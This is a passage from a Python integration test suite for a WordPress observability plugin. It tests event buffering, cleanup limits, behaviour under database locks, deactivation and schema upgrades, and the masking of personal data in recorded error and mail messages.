                    visit("/")
                    self.assertGreater(last_id(), 300)
                    self.assertLessEqual(self.force()["buffer_dropped"], 1)
        finally:
            shell("rm wp-content/mu-plugins/no-drop.php")

    def test_late_tasks(self):
        php("wp_schedule_single_event( time() - 1200, 'test_late_task' ); wp_schedule_single_event( time() - 60, 'test_recent_task' );")
        try:
            late = int(php("echo count_late_tasks( time() );"))
            php("wp_clear_scheduled_hook( 'test_late_task' );")
            self.assertEqual(int(php("echo count_late_tasks( time() );")), late - 1)
        finally:
            php("wp_clear_scheduled_hook( 'test_late_task' ); wp_clear_scheduled_hook( 'test_recent_task' );")

    def test_answer_lost_on_the_way(self):
        # The site answered, the collector received nothing and stayed off: the rows deleted since are losses.
        for _ in range(5):
            visit("/")
        time.sleep(6)
        h = pull(self.token, limit=1)[1]
        read, stream = int(h["X-Centobs-Cursor"]), h["X-Centobs-Stream"]
        self.force(read, stream)
        pull(self.token, after=read, stream=stream)  # Lost answer.
        set_max_rows("2")
        expected = last_id() - 2 - read
        self.assertGreater(expected, 2)
        self.assertEqual(self.force(read, stream)["buffer_dropped"], expected)


class Cleanup(unittest.TestCase):
    def tearDown(self):
        wp("config", "delete", "CENTOBS_MAX_ROWS", check=False)

    def test_old_rows_deleted_except_the_last(self):
        token = set_token()
        visit("/")
        sql(f"UPDATE {TABLE} SET ts_ms = ts_ms - {4 * DAY * 1000}")
        end = last_id()
        pull(token)
        self.assertEqual(count_rows(f"id < {end}"), 0)
        self.assertGreaterEqual(last_id(), end)

    def test_ceiling_without_any_pull(self):
        # The random draw depends neither on the numbering step (replicated servers) nor on the number of rows per write.
        set_max_rows("50")
        for step, rows in ((1, 1), (2, 1), (3, 1), (1, 2), (2, 2)):
            with self.subTest(step=step, rows=rows):
                n = php(f"""
                    $wpdb->query( 'SET SESSION auto_increment_increment = {step}' );
                    $lot = array_fill( 0, {rows}, array( 'event_name' => 'request' ) );
                    with_short_waits( function () use ( $lot ) {{
                        for ( $i = 0; $i < 1500; $i++ ) {{ insert_events( $lot, now_ms() ); clean_up_sometimes(); }}
                    }} );
                    echo $wpdb->get_var( 'SELECT COUNT(*) FROM ' . table() );""")
                self.assertLess(int(n), 50 + 1000 * rows)

    def test_ceiling_counts_rows_not_numbers(self):
        set_max_rows("100")
        php("""
            $wpdb->query( 'SET SESSION auto_increment_increment = 7' );
            for ( $i = 0; $i < 300; $i++ ) { insert_events( array( array( 'event_name' => 'request' ) ), now_ms() ); }
            with_short_waits( fn() => clean_up( 100 ) );""")
        self.assertEqual(count_rows(), 100)

    def test_visits_clean_up(self):
        set_max_rows("50")
        add_rows(2500)
        for _ in range(30):  # One chance in a hundred per visit: 1,500 visits without a cleanup do not happen.
            before = count_rows()
            for _ in range(50):
                visit("/wp-json/no/such/route")
            if count_rows() < before:
                return
        self.fail("no cleanup")

    def test_absurd_ceiling_ignored(self):
        for value, expected in (("0", 50000), ("-5", 50000), ("'abc'", 50000), ("''", 50000), ("array()", 50000), ("1.5", 50000), ("true", 50000),
                                ("200", 200), ("'200'", 200), ("999999999", 200000)):
            with self.subTest(value):
                wp("config", "set", "CENTOBS_MAX_ROWS", value, "--raw")
                self.assertEqual(php("echo max_rows();"), str(expected))

    def test_daily_task(self):
        self.assertIn("centobs_cleanup,", scheduled())
        visit("/")
        sql(f"UPDATE {TABLE} SET ts_ms = ts_ms - {4 * DAY * 1000}")
        visit("/")
        add_rows(1, ts_ms=int((time.time() + 90 * DAY) * 1000))  # Written while the clock was ahead: it would never get old.
        visit("/")
        wp("cron", "event", "run", "centobs_cleanup")
        self.assertEqual(count_rows(f"ts_ms NOT BETWEEN (UNIX_TIMESTAMP()-{3 * DAY})*1000 AND (UNIX_TIMESTAMP()+60)*1000"), 0)

    def test_fast_at_the_highest_ceiling(self):
        highest = int(php("echo HIGHEST_MAX_ROWS;"))
        set_max_rows(str(highest))
        try:
            add_rows(highest + 10, data="x" * 250)
            ms = float(php("$t = hrtime( true ); with_short_waits( fn() => clean_up( 2 ) ); echo ( hrtime( true ) - $t ) / 1e6;"))
            print(f"cleanup at {highest} rows: {ms:.0f} ms")
            self.assertLess(ms, 700)
            self.assertLessEqual(count_rows(), highest)
        finally:
            sql(f"TRUNCATE {TABLE}")


class Locks(unittest.TestCase):
    MARKER = f"{UPLOADS}/pause"

    def setUp(self):
        self.token = set_token()
        wp("config", "set", "DISABLE_WP_CRON", "true", "--raw")  # Otherwise WordPress itself waits for wp_options.
        time.sleep(3)
        self.end_pause()
        visit("/hello-world/")

    def tearDown(self):
        wp("config", "delete", "DISABLE_WP_CRON")
        self.end_pause()

    def end_pause(self):
        shell(f"rm -f {self.MARKER}")

    def age_pause(self):
        shell(f"test -f {self.MARKER} && touch -d @{int(time.time()) - 61} {self.MARKER}")

    def test_lock_of_a_backup(self):
        before = last_id()
        with lock(f"{TABLE} READ"):
            with concurrent.futures.ThreadPoolExecutor(8) as ex:
                results = list(ex.map(lambda _: timed(visit, "/hello-world/"), range(8)))
            self.assertEqual({r[0] for _, r in results}, {200})
            self.assertLess(max(s for s, _ in results), 4)
            for path in ("/hello-world/", "/wp-json/wp/v2/posts/1", "/wp-login.php"):
                s, r = timed(visit, path)
                self.assertEqual(r[0], 200)
                self.assertLess(s, 0.9, path)  # Paused: no more waiting.
            self.assertLess(timed(visit, "/wp-login.php", {"log": "x", "pwd": "x"})[0], 1.2)
            s, r = timed(pull, self.token)  # Reading remains possible under a read lock.
            self.assertEqual(r[0], 200)
            self.assertTrue(r[2])
            self.assertLess(s, 0.9)
            # The pause is over and the lock still there: a single request tries, the others do not wait.
            self.age_pause()
            self.assertGreater(timed(visit, "/hello-world/")[0], 1)
            self.assertLess(timed(visit, "/hello-world/")[0], 0.9)
        self.assertEqual(events(before), [])
        visit("/hello-world/")
        self.assertEqual(events(before), [])  # Still paused, one minute at most.
        self.age_pause()
        self.assertEqual(recorded("/hello-world/")[1]["route"], "page:post")
        self.assertEqual(shell(f"ls {self.MARKER} 2>/dev/null || echo gone"), "gone")

    def test_one_request_tries_after_the_pause(self):
        shell(f"mkdir -p {UPLOADS} && touch {self.MARKER}")
        self.age_pause()
        answers = "echo wp_json_encode( array( is_paused(), Request_State::$probing ) );"
        self.assertEqual(json.loads(php(answers)), [False, True])
        self.assertEqual(json.loads(php(answers)), [True, False])  # The first one has not finished: the next ones do not try.

    def test_a_pull_also_ends_the_pause(self):
        with lock(f"{TABLE} READ"):
            visit("/hello-world/")
        self.age_pause()
        self.assertEqual(pull(self.token)[0], 200)
        self.assertEqual(recorded("/hello-world/")[1]["route"], "page:post")

    def test_every_table_read_only(self):
        wp("option", "update", "centobs_last_state", "1")
        with lock(f"{TABLE} READ, wp_options READ"):
            for token, code, most in (("centobs_" + "f" * 43, 404, 2.5), ("wrong", 404, 0.9), (self.token, 200, 0.9)):
                s, r = timed(pull, token)
                self.assertEqual(r[0], code)
                self.assertLess(s, most)
            self.end_pause()
            s, r = timed(pull, self.token)
            self.assertEqual(r[0], 200)
            self.assertLess(s, 2.5)

    def test_exclusive_lock(self):
        with lock(f"{TABLE} WRITE"):
            for call, code in ((lambda: visit("/hello-world/"), 200), (lambda: pull(self.token), 503)):
                s, r = timed(call)
                self.assertEqual(r[0], code)
                self.assertLess(s, 2.5)
            admin = Browser().log_in("test-admin")
            s, r = timed(admin, SETTINGS)
            self.assertEqual(r[0], 200)
            self.assertLess(s, 0.9)  # Paused: this page does not wait either.
            self.assertIn("Table busy", r[2])

    def test_wordpress_gets_its_timeouts_back(self):
        self.assertIn("waits=77,33", visit("/hello-world/?test_session=1")[2])
        with lock(f"{TABLE} READ"):
            self.assertIn("waits=77,33", visit("/hello-world/?test_session=1")[2])

    def test_marker_that_cannot_be_deleted(self):
        with lock(f"{TABLE} READ"):
            visit("/hello-world/")
        self.age_pause()
        shell(f"chmod 555 {UPLOADS}")
        try:
            for _ in range(3):
                self.assertEqual(recorded("/hello-world/")[1]["route"], "page:post")
        finally:
            shell(f"chmod 755 {UPLOADS}")

    def test_folder_not_writable(self):
        self.assertIn("/wp-content/uploads/", php("echo pause_file();"))
        shell(f"mkdir -p {UPLOADS} && chmod 555 {UPLOADS}")
        try:
            with lock(f"{TABLE} READ"):
                for _ in range(2):  # The pause cannot be noted: each page waits one second, never more.
                    self.assertLess(timed(visit, "/hello-world/")[0], 2.5)
            self.assertEqual(shell("ls /tmp | grep -c centobs || true", "web"), "0")
        finally:
            shell(f"chmod 755 {UPLOADS}")


class Environment(unittest.TestCase):
    REPLACEMENT = "<?php\n$GLOBALS['wpdb'] = new class( DB_USER, DB_PASSWORD, DB_NAME, DB_HOST ) extends wpdb {};\n"

    def tearDown(self):
        shell("rm -f wp-content/db.php")
        wp("plugin", "activate", SLUG, check=False)
        time.sleep(3)

    def replace_database_class(self):
        shell("cat > wp-content/db.php", stdin=self.REPLACEMENT)
        time.sleep(3)

    def test_reasons(self):
        for args, expected in (("false, 8, $base", "none"), ("false, 8, $qm", "none"), ("true, 8, $base", "multisite"),
                               ("false, 4, $base", "32bit"), ("false, 8, $sqlite", "not_mysql"), ("false, 8, $hyper", "custom_database_class")):
            with self.subTest(args):
                self.assertEqual(wp("eval", """
                    class hyperdb extends wpdb { public function __construct() {} } class QM_DB extends wpdb { public function __construct() {} }
                    $base = $GLOBALS['wpdb']; $hyper = new hyperdb(); $hyper->dbh = $base->dbh; $qm = new QM_DB(); $qm->dbh = $base->dbh;
                    $sqlite = clone $base; $sqlite->dbh = new stdClass();
                    echo CentralObservabilityConnector\\incompatibility_reason( %s ) ?? 'none';""" % args), expected)

    def test_refused_at_activation(self):
        wp("plugin", "deactivate", SLUG)
        self.replace_database_class()
        r = subprocess.run(["docker", "compose", "exec", "-T", "cli", "wp", "plugin", "activate", SLUG], cwd=HERE, capture_output=True, text=True)
        self.assertIn("replaces the usual database access", r.stdout + r.stderr)
        self.assertNotIn(SLUG, wp("option", "get", "active_plugins", "--format=json"))

    def test_stopped_later(self):
        self.replace_database_class()
        before = last_id()
        page = Browser().log_in("test-admin")("/wp-admin/index.php")
        self.assertEqual(page[0], 200)
        self.assertIn("Central Observability Connector is stopped", page[2])
        self.assertEqual(events(before), [])
        shell("rm wp-content/db.php")
        time.sleep(3)
        self.assertEqual(recorded("/")[1]["route"], "front")

    def test_stopped_plugin_still_deletes(self):
        visit("/")
        sql(f"UPDATE {TABLE} SET ts_ms = ts_ms - {4 * DAY * 1000}")
        self.replace_database_class()
        wp("cron", "event", "run", "centobs_cleanup")
        self.assertEqual(count_rows(), 0)
        add_rows(1)
        wp("plugin", "deactivate", SLUG)
        self.assertEqual(count_rows(), 0)


class Deactivation(unittest.TestCase):
    def tearDown(self):
        wp("plugin", "activate", SLUG, check=False)
        shell(f"rm -f {UPLOADS}/pause")

    def deactivate(self):
        admin = Browser().log_in("test-admin")
        page = admin("/wp-admin/plugins.php")[2]
        link = re.search(rf'href="(plugins\.php\?action=deactivate[^"]*{SLUG}[^"]*)"', page)[1].replace("&amp;", "&")
        return admin("/wp-admin/" + link)

    def test_waits_for_a_short_lock(self):
        visit("/")
        with concurrent.futures.ThreadPoolExecutor(1) as ex:
            with lock(f"{TABLE} READ"):
                job = ex.submit(self.deactivate)
                time.sleep(3)
            self.assertEqual(job.result()[0], 302)
        self.assertEqual(count_rows(), 0)

    def test_long_lock_warns_and_purges_later(self):
        visit("/")
        with lock(f"{TABLE} READ"):
            seconds, (code, _, body) = timed(self.deactivate)
            self.assertLess(seconds, 15)
        self.assertEqual(code, 200)
        self.assertIn("could not be emptied", body)
        self.assertNotIn(SLUG, wp("option", "get", "active_plugins", "--format=json"))
        self.assertGreater(count_rows(), 0)
        wp("plugin", "activate", SLUG)
        self.assertEqual(count_rows(), 0)
        self.assertEqual(wp("option", "get", "centobs_purge_pending", check=False), "")

    def test_activation_and_deletion_do_not_wait_for_the_lock(self):
        visit("/")
        with lock(f"{TABLE} READ"):
            self.deactivate()
            seconds, _ = timed(wp, "plugin", "activate", SLUG)
            self.assertLess(seconds, 12)
            wp("plugin", "deactivate", SLUG)
            seconds, out = timed(compose, "exec", "-T", "cli", "sh", "-c", f"wp plugin uninstall {SLUG} 2>&1; true")
            self.assertLess(seconds, 15)
            self.assertIn("locked", out)
        # Nothing was half deleted: the plugin is still there and can be deleted later.
        self.assertNotEqual(sql(OUR_OPTIONS), "")
        shell(f"test -f wp-content/plugins/{SLUG}/uninstall.php")
        self.assertEqual(wp("plugin", "activate", SLUG)[:7], "Plugin ")
        shell(f"rm -f {UPLOADS}/pause")  # Left by the visits made under the lock.
        self.assertEqual(recorded("/")[1]["route"], "front")

    def test_purge_is_tried_again_until_the_lock_ends(self):
        visit("/")
        with lock(f"{TABLE} READ"):
            wp("plugin", "deactivate", SLUG)
            wp("plugin", "activate", SLUG)
        shell(f"rm -f {UPLOADS}/pause")
        visit("/")  # Empties the table: numbers start again.
        self.assertEqual(count_rows(), 1)
        self.assertEqual(recorded("/")[1]["route"], "front")
        self.assertEqual(wp("option", "get", "centobs_purge_pending", check=False), "")
        self.assertEqual(wp("option", "get", "centobs_schema"), "2")

    def test_deletion_when_the_table_is_missing_or_refuses(self):
        self.addCleanup(wp, "plugin", "install", f"/dist/{SLUG}.zip", "--force", "--activate")
        wp("plugin", "deactivate", SLUG)
        shell("mkdir -p wp-content/mu-plugins && cat > wp-content/mu-plugins/no-drop.php", stdin=NO_DROP + """
            add_filter( 'query', fn( $q ) => str_starts_with( $q, 'DELETE FROM `wp_centobs' ) ? 'DELETE FROM forbidden' : $q );""")
        try:
            out = compose("exec", "-T", "cli", "sh", "-c", f"wp plugin uninstall {SLUG} 2>&1; true")
            self.assertIn("could not be emptied", out)
            self.assertNotIn("locked", out)
            sql(f"DROP TABLE {TABLE}")
            wp("plugin", "uninstall", SLUG)
        finally:
            shell("rm wp-content/mu-plugins/no-drop.php")
        self.assertEqual(sql(OUR_OPTIONS), "")

    def test_deletion_without_the_right_to_drop(self):
        # The rows go, even if the empty table has to stay.
        visit("/")
        shell("mkdir -p wp-content/mu-plugins && cat > wp-content/mu-plugins/no-drop.php", stdin=NO_DROP)
        try:
            wp("plugin", "deactivate", SLUG)
            add_rows(3)
            wp("plugin", "uninstall", SLUG)
        finally:
            shell("rm wp-content/mu-plugins/no-drop.php")
            wp("plugin", "install", f"/dist/{SLUG}.zip")
        self.assertEqual(count_rows(), 0)
        self.assertEqual(sql(OUR_OPTIONS), "")

    def test_another_plugin_redirects_during_a_bulk_deactivation(self):
        # WordPress has not saved anything yet: "is deactivated" would be false.
        admin = Browser().log_in("test-admin")
        nonce = re.search(r'name="_wpnonce" value="([0-9a-f]+)"', admin("/wp-admin/plugins.php")[2])[1]
        wp("option", "update", "test_redirect", "1")
        visit("/")
        try:
            with lock(f"{TABLE} READ"):
                body = urllib.parse.urlencode([("action", "deactivate-selected"), ("_wpnonce", nonce), ("checked[]", f"{SLUG}/{SLUG}.php"),
                                               ("checked[]", "neighbour-plugin/neighbour-plugin.php")]).encode()
                code, _, page = admin("/wp-admin/plugins.php", body)
        finally:
            wp("option", "delete", "test_redirect")
        self.assertEqual(code, 302, page[:300])
        self.assertIn(SLUG, wp("option", "get", "active_plugins", "--format=json"))


class Schema(unittest.TestCase):
    def test_table_name_in_another_case(self):
        # Some servers keep table names in lower case, whatever the case of the prefix.
        self.assertEqual(php("""
            $wpdb->prefix = 'WP_';
            add_filter( 'query', fn( $q ) => str_starts_with( $q, 'SHOW TABLES' ) ? "SELECT 'wp_centobs_events'" : $q );
            echo table_exists( table() ) ? 'yes' : 'no';"""), "yes")

    def test_update_without_activation(self):
        self.assertEqual(wp("option", "get", "centobs_schema"), "2")
        sql(f"ALTER TABLE {TABLE} DROP COLUMN failed_logins")
        self.assertIn("table is missing or damaged", Browser().log_in("test-admin")(SETTINGS)[2])
        stream = wp("option", "get", "centobs_stream")
        wp("cron", "event", "delete", "centobs_cleanup")
        # In SQL: any wp-cli command would load the plugin and repair the table before the visit does.
        sql("UPDATE wp_options SET option_value = '0' WHERE option_name = 'centobs_schema'")
        self.assertEqual(visit("/")[0], 200)
        self.assertEqual(recorded("/")[1]["route"], "front")
        self.assertEqual(wp("option", "get", "centobs_schema"), "2")
        self.assertEqual(wp("option", "get", "centobs_stream"), stream)
        self.assertIn("centobs_cleanup", scheduled())

    def test_update_from_the_first_version(self):
        token = set_token()
        with tempfile.TemporaryDirectory() as d:
            files = [f"{SLUG}.php", "uninstall.php", "includes", "languages", "readme.txt", "LICENSE"]
            subprocess.run(["git", "archive", "--format=zip", f"--prefix={SLUG}/", "-o", f"{d}/first.zip", "v0.1.0", *files], cwd=HERE.parent, check=True)
            compose("cp", f"{d}/first.zip", "cli:/tmp/first.zip")
        install = lambda path: (wp("plugin", "install", path, "--force"), time.sleep(3))  # PHP keeps the previous files for 2 seconds.
        try:
            install("/tmp/first.zip")
            sql(f"DELETE FROM wp_options WHERE option_name IN ({', '.join(repr(name) for name in OFF)})")
            sql("UPDATE wp_options SET option_value = '1' WHERE option_name = 'centobs_schema'")
            before = last_id()
            self.assertEqual(recorded("/?test_exception=1")[1]["fatal"], True)
            self.assertEqual((wp("option", "get", "centobs_schema"), loaded_options()), ("1", {}))
        finally:
            install(f"/dist/{SLUG}.zip")
        visit("/hello-world/")
        self.assertEqual((wp("option", "get", "centobs_schema"), loaded_options()), ("2", OFF))
        self.assertEqual(visit("/?test_client=1")[0], 500)
        time.sleep(6)
        code, _, body = pull(token, before)
        found = [json.loads(line) for line in body.splitlines()]
        self.assertEqual((code, [e["route"] for e in found if e["event_name"] == "request"]), (200, ["other", "page:post", "other"]))
        self.assertEqual(set().union(*found) & MESSAGES, set())

    def test_an_update_keeps_the_choices(self):
        wp("option", "update", "centobs_admin_logins", "1")
        try:
            sql("UPDATE wp_options SET option_value = '1' WHERE option_name = 'centobs_schema'")
            visit("/")
            self.assertEqual((wp("option", "get", "centobs_schema"), loaded_options()), ("2", {**OFF, "centobs_admin_logins": "1"}))
        finally:
            wp("option", "update", "centobs_admin_logins", "0")

    def test_lost_daily_task_is_scheduled_again(self):
        wp("cron", "event", "delete", "centobs_cleanup")
        Browser().log_in("test-admin")("/wp-admin/index.php")
        self.assertIn("centobs_cleanup", scheduled())

    def test_activation_repairs(self):
        sql(f"ALTER TABLE {TABLE} DROP COLUMN failed_logins")
        wp("plugin", "deactivate", SLUG)
        wp("plugin", "activate", SLUG)
        self.assertEqual(recorded("/")[1]["route"], "front")


class Messages(unittest.TestCase):
    """The text of errors, off by default. The known limits of the masking are in message-cases.php."""

    def setUp(self):
        for option in ("centobs_error_messages", "centobs_php_warnings"):
            wp("option", "update", option, "1")

    def tearDown(self):
        for option in ("centobs_error_messages", "centobs_php_warnings"):
            wp("option", "update", option, "0")

    def messages(self, *a, **k):
        e = recorded(*a, **k)[1]
        return {name: text for name, text in e.items() if name in MESSAGES}

    def test_off_by_default(self):
        for value in (None, "0", "yes"):
            wp("option", "delete", "centobs_error_messages", check=False) if value is None else wp("option", "update", "centobs_error_messages", value)
            for path in ("/?test_client=1", "/?test_mail=1", "/?test_errors=user", "/?test_memory=1"):
                with self.subTest(value=value, path=path):
                    self.assertEqual(self.messages(path), {})

    def test_one_message_of_each_kind(self):
        self.assertEqual(self.messages("/?test_client=1"), {"fatal_message": "Client Dupont unknown, see {email}"})
        # The first one, however many there are.
        self.assertEqual(self.messages("/?test_errors=notice,silenced,user,missing,storm"), {"warning_message": "Stock of {email} is low"})
        self.assertEqual(self.messages("/?test_errors=missing,user"), {"warning_message": "Undefined array key {quoted}"})
        self.assertEqual(self.messages("/?test_mail=2"), {"mail_message": "Could not instantiate mail function."})
        self.assertRegex(self.messages("/?test_memory=1")["fatal_message"], r"^Allowed memory size of \d+ bytes exhausted \(tried to allocate \d+ bytes\)$")
        # The text of a failed call often holds the full address: never kept.
        self.assertEqual(self.messages("/?test_call=dns,closed,tls,invalid"), {})

    def test_warnings_without_their_option(self):
        wp("option", "update", "centobs_php_warnings", "0")
        self.assertEqual(self.messages("/?test_errors=user"), {})

    def test_what_the_visitor_sent(self):
        hidden = {"fatal_message": "Client {request} unknown, see {email}"}
        path = "/?test_client=1"
        form = {"client": "Dupont"}
        self.assertEqual(self.messages(path + "&client=DUPONT"), hidden)
        self.assertEqual(self.messages(path + "&client=O%27Dupont"), hidden)
        self.assertEqual(self.messages(path, form), hidden)
        self.assertEqual(self.messages(path, form, method="PUT"), hidden)
        self.assertEqual(self.messages("/wp-json/x" + path[1:], json.dumps(form).encode(), {"Content-Type": "application/json"}), hidden)
        self.assertEqual(self.messages("/Du%70ont/" + path[1:]), hidden)
        self.assertEqual(self.messages(path, headers={"Cookie": "client=Dupont"}), hidden)
        self.assertEqual(self.messages(path, headers={"Referer": "https://example.org/dupont"}), hidden)
        self.assertEqual(self.messages(path, headers={"X-Customer": "Dupont"}), hidden)
        # A body that PHP does not read, although a plugin has filled $_POST since.
        self.assertEqual(self.messages(path + "&test_filled=1", b"Dupont", {"Content-Type": "text/plain"}), hidden)

    def test_what_the_visitor_sent_then_a_plugin_changed(self):
        hidden = {"fatal_message": "Client {request} unknown, see {email}"}
        path = "/?test_client=1&test_changed=1"
        self.assertEqual(self.messages(path, *multipart("client", "Dupont")), hidden)
        self.assertEqual(self.messages(path, *multipart("photo", "x", "Dupont.jpg")), hidden)
        self.assertEqual(self.messages("/Dupont/" + path[1:]), hidden)
        self.assertEqual(self.messages(path, headers={"Cookie": "client=Dupont"}), hidden)

    def test_who_is_logged_in(self):
        wp("user", "update", "test-editor", "--display_name=Marie Dupont")
        try:
            self.assertEqual(self.messages("/?test_client=1", browser=Browser().log_in("test-editor")),
                             {"fatal_message": "Client {request} unknown, see {email}"})
            # wp_logout() replaces the current account.
            self.assertEqual(self.messages("/?test_client=1&test_logout=1", browser=Browser().log_in("test-editor")),
                             {"fatal_message": "Client {request} unknown, see {email}"})
        finally:
            wp("user", "update", "test-editor", "--display_name=test-editor")

    def test_no_message_if_it_cannot_be_compared(self):
        # Otherwise, sending one field too many would switch the protection off.
        for data in ({f"f{n}": f"v{n}" for n in range(501)}, {"x": "y " * 33000}):
            code, e = recorded("/?test_client=1", data)
            self.assertEqual((code, e["fatal_class"], "fatal_message" in e), (500, "DomainException", False))

    def test_no_message_if_it_cannot_be_isolated(self):
        for path in ("/?test_previous=1", "/?test_talkative=Dupont"):
            self.assertEqual(self.messages(path), {})

    # Each e-mail names another person or domain in one field. WordPress removes all of them but "to" from the data of the error.
    MAIL = {"to": "a1@one.example", "headers": ["From: Shop <b2@two.example>", "Cc: c3@three.example", "Bcc: d4@four.example", "Reply-To: e5@five.example"]}

    def refused_mails(self, cases):
        """Messages recorded when a real mail server refuses these e-mails: (its answer, what differs from MAIL, command refused)."""
        cases = [{**self.MAIL, **mail, "reply": f"{command}\n550 {text}"} for text, mail, command in cases]
        return json.loads(php("""
            add_action( 'phpmailer_init', function ( $mailer ) {
                $mailer->isSMTP();
                $mailer->Host = '127.0.0.1';
                $mailer->Port = 2525;
                $mailer->SMTPAuth = isset( $GLOBALS['test_login'] );
                $mailer->Username = $GLOBALS['test_login'] ?? '';
                $mailer->Password = 'x';
            } );
            $file   = wp_tempnam();
            $server = proc_open( array( PHP_BINARY, WP_PLUGIN_DIR . '/neighbour-plugin/smtp.php', $file ), array(), $pipes );
            for ( $i = 0; $i < 100 && ! ( $ready = @fsockopen( '127.0.0.1', 2525 ) ); $i++ ) {
                usleep( 50000 );
            }
            fclose( $ready );
            $found = array();
            foreach ( json_decode( <<<'E'
""" + json.dumps(cases) + """
E, true ) as $mail ) {
                file_put_contents( $file, $mail['reply'] );
                $GLOBALS['test_login']        = $mail['login'] ?? null;
                Request_State::$mail_failures = 0;
                Request_State::$mail_message  = null;
                $sent    = wp_mail( $mail['to'], 'Subject', 'Text', $mail['headers'] );
                $found[] = $sent || 1 !== Request_State::$mail_failures ? 'not refused' : background_failures( false )['mail_message'] ?? null;
            }
            proc_terminate( $server );
            unlink( $file );
            echo wp_json_encode( $found );"""))

    def test_message_about_a_correspondent(self):
        # Mail servers repeat the name of an account, which has no recognisable shape. "In doubt" means no message.
        person = "Jane Doe <jane.doe@dupont-martin.example>"
        fields = {"to": {"to": person}, "second to": {"to": ["a1@one.example", person]}}
        for n, field in enumerate(("From", "Cc", "Bcc", "Reply-To")):
            headers = list(self.MAIL["headers"])
            headers[n] = f"{field}: {person}"
            fields[field] = {"headers": headers}
        cases = []
        for mail in fields.values():
            for text in ("User jane.doe unknown", "no mailbox JANE here", "Doe: refused",
                         "Host dupont-martin.example not found", "mx.DUPONT-MARTIN.example. down"):
                cases += [(text, mail, "RCPT TO"), (text, mail, "MAIL FROM")]
        accents = {"headers": ["Cc: =?UTF-8?Q?H=C3=A9l=C3=A8ne?= <c3@three.example>",
                               "Bcc: \u00c9LODIE <d4@four.example>"]}
        cases += [("User helene unknown", {"headers": ["Cc: H\u00e9l\u00e8ne <c3@three.example>"]}, "RCPT TO"), ("\u00e9lodie refused", accents, "RCPT TO"),
                  ("one@x.example,jane.doe refused", {"to": person}, "RCPT TO"), ("one@x.example(jane.doe) refused", {"to": person}, "RCPT TO"),
                  ("x refused", {"to": [f"a{n}@example.com" for n in range(51)]}, "RCPT TO")]
        for login in ("jane.doe", "jane.doe@dupont-martin.example"):  # Account on the mail server.
            cases += [("Sender address rejected: not owned by user jane.doe", {"login": login}, command) for command in ("MAIL FROM", "RCPT TO")]
        cases.append(("dupont-martin.example disabled", {"login": "jane.doe@dupont-martin.example"}, "RCPT TO"))
        for case, found in zip(cases, self.refused_mails(cases)):
            self.assertIsNone(found, case)

    def test_message_about_nobody(self):
        full, janet = self.refused_mails([("Mailbox full", {"login": "shop"}, "RCPT TO"), ("Janet refused", {"to": "jane@one.example"}, "RCPT TO")])
        self.assertRegex(full, r"^SMTP Error: The following recipients failed: \{email\} Mailbox full")
        self.assertIn("Janet refused", janet)

    def test_failure_reported_by_another_plugin(self):
        # Without the mailer of this very e-mail, nobody knows who else it names.
        self.assertEqual(self.failed_mail("User jane unknown", "b@example.com"), None)
        self.assertEqual(self.failed_mail("User jane unknown", "b@example.com", "c@example.com"), None)
        self.assertEqual(self.failed_mail("Mailbox full", "b@example.com", "b@example.com"), "Mailbox full")
        self.assertEqual(self.failed_mail("x" * 70000, "b@example.com", "b@example.com"), None)
        for to in (None, [["b@example.com"]], [], 5):
            self.assertEqual(self.failed_mail("Mailbox full", to, "b@example.com"), None)

    def failed_mail(self, text, to, in_mailer=None):
        data = json.dumps([text, to, in_mailer])
        return json.loads(php(f"list( $text, $to, $in_mailer ) = json_decode( <<<'E'\n{data}\nE, true );"
                              "foreach ( array( 'PHPMailer', 'Exception' ) as $file ) { require_once ABSPATH . WPINC . \"/PHPMailer/$file.php\"; }"
                              "if ( $in_mailer ) { $GLOBALS['phpmailer'] = new \\PHPMailer\\PHPMailer\\PHPMailer( true );"
                              "$GLOBALS['phpmailer']->addAddress( $in_mailer ); }"
                              "do_action( 'wp_mail_failed', new \\WP_Error( 'x', $text, array( 'to' => $to ) ) );"
                              "do_action( 'wp_mail_failed', new \\WP_Error( 'x', 'second', array( 'to' => 'b@example.com' ) ) );"
                              "echo wp_json_encode( background_failures( false )['mail_message'] ?? null );"))

    def test_odd_failure(self):
        self.assertEqual(php("do_action( 'wp_mail_failed' ); do_action( 'wp_mail_failed', 'x' ); count_mail_failure( new \\WP_Error( 'x', array( 'x' ) ) );"
                             "echo wp_json_encode( background_failures( false ) );"), '{"mail_failures":3}')

    def test_error_still_visible_to_other_plugins(self):
        try:
            FatalErrors("test_other_plugins_still_see_the_error").debug()
        finally:
            sql(f"DELETE FROM {TABLE} WHERE data LIKE '%secret-message%'")  # Not sent by the visitor there. See the Privacy class.

    def test_masking_alone(self):
        shell("cat > /tmp/message-cases.php", stdin=(HERE / "message-cases.php").read_text())
        for jit in (0, 1):
            out = compose("exec", "-T", "cli", "php", "-d", f"pcre.jit={jit}", "/tmp/message-cases.php",
                          f"/var/www/html/wp-content/plugins/{SLUG}/includes/messages.php", check=False)
            self.assertTrue(out.endswith("all good"), out[-1500:])


class KnownLimits(unittest.TestCase):
    """Known cases where a request is not recorded (see the readme). The next one always is."""

    def test_exit_at_the_end_or_forgotten_transaction(self):
        for case in ("test_exit", "test_broken_end", "test_open_transaction"):
            with self.subTest(case):
                before = last_id()
                self.assertIn(visit(f"/hello-world/?{case}=1")[0], (200, 500))
                self.assertEqual(events(before), [])
                self.assertEqual(recorded("/hello-world/")[1]["route"], "page:post")

    def test_failed_task_with_alternate_wp_cron(self):
        # WordPress then runs the tasks inside a visit, in a function: nothing tells which hook is the task.
        background = Background()
        background.setUp()
        wp("config", "set", "ALTERNATE_WP_CRON", "true", "--raw")
        try:
            time.sleep(3)
            background.set_tasks("test_task_exception")
            e = recorded("/hello-world/")[1]
            self.assertTrue(e["fatal"])
            self.assertNotIn("cron_hook", e)
        finally:
            wp("config", "delete", "ALTERNATE_WP_CRON")
            time.sleep(3)
            background.tearDown()


class Settings(unittest.TestCase):
    FINGERPRINT = hashlib.sha256(b"test").hexdigest()

    @classmethod
    def setUpClass(cls):
        cls.admin = Browser().log_in("test-admin")
        cls.editor = Browser().log_in("test-editor")

    def nonce(self, page, action):
        m = re.search(r'name="action" value="%s".*?name="_wpnonce" value="([0-9a-f]+)"' % action, page, re.S)
        self.assertTrue(m, f"form {action} missing")
        return m[1]

    def post(self, browser, action, **fields):
        return browser("/wp-admin/admin-post.php", {"action": action, **fields})

    def test_save_then_revoke(self):
        wp("option", "delete", "centobs_fingerprint", check=False)
        page = self.admin(SETTINGS)[2]
        for text in ("Central Observability Connector", "Last pull", "Events stored", "Fingerprint"):
            self.assertIn(text, page)
        n = self.nonce(page, "centobs_save_fingerprint")
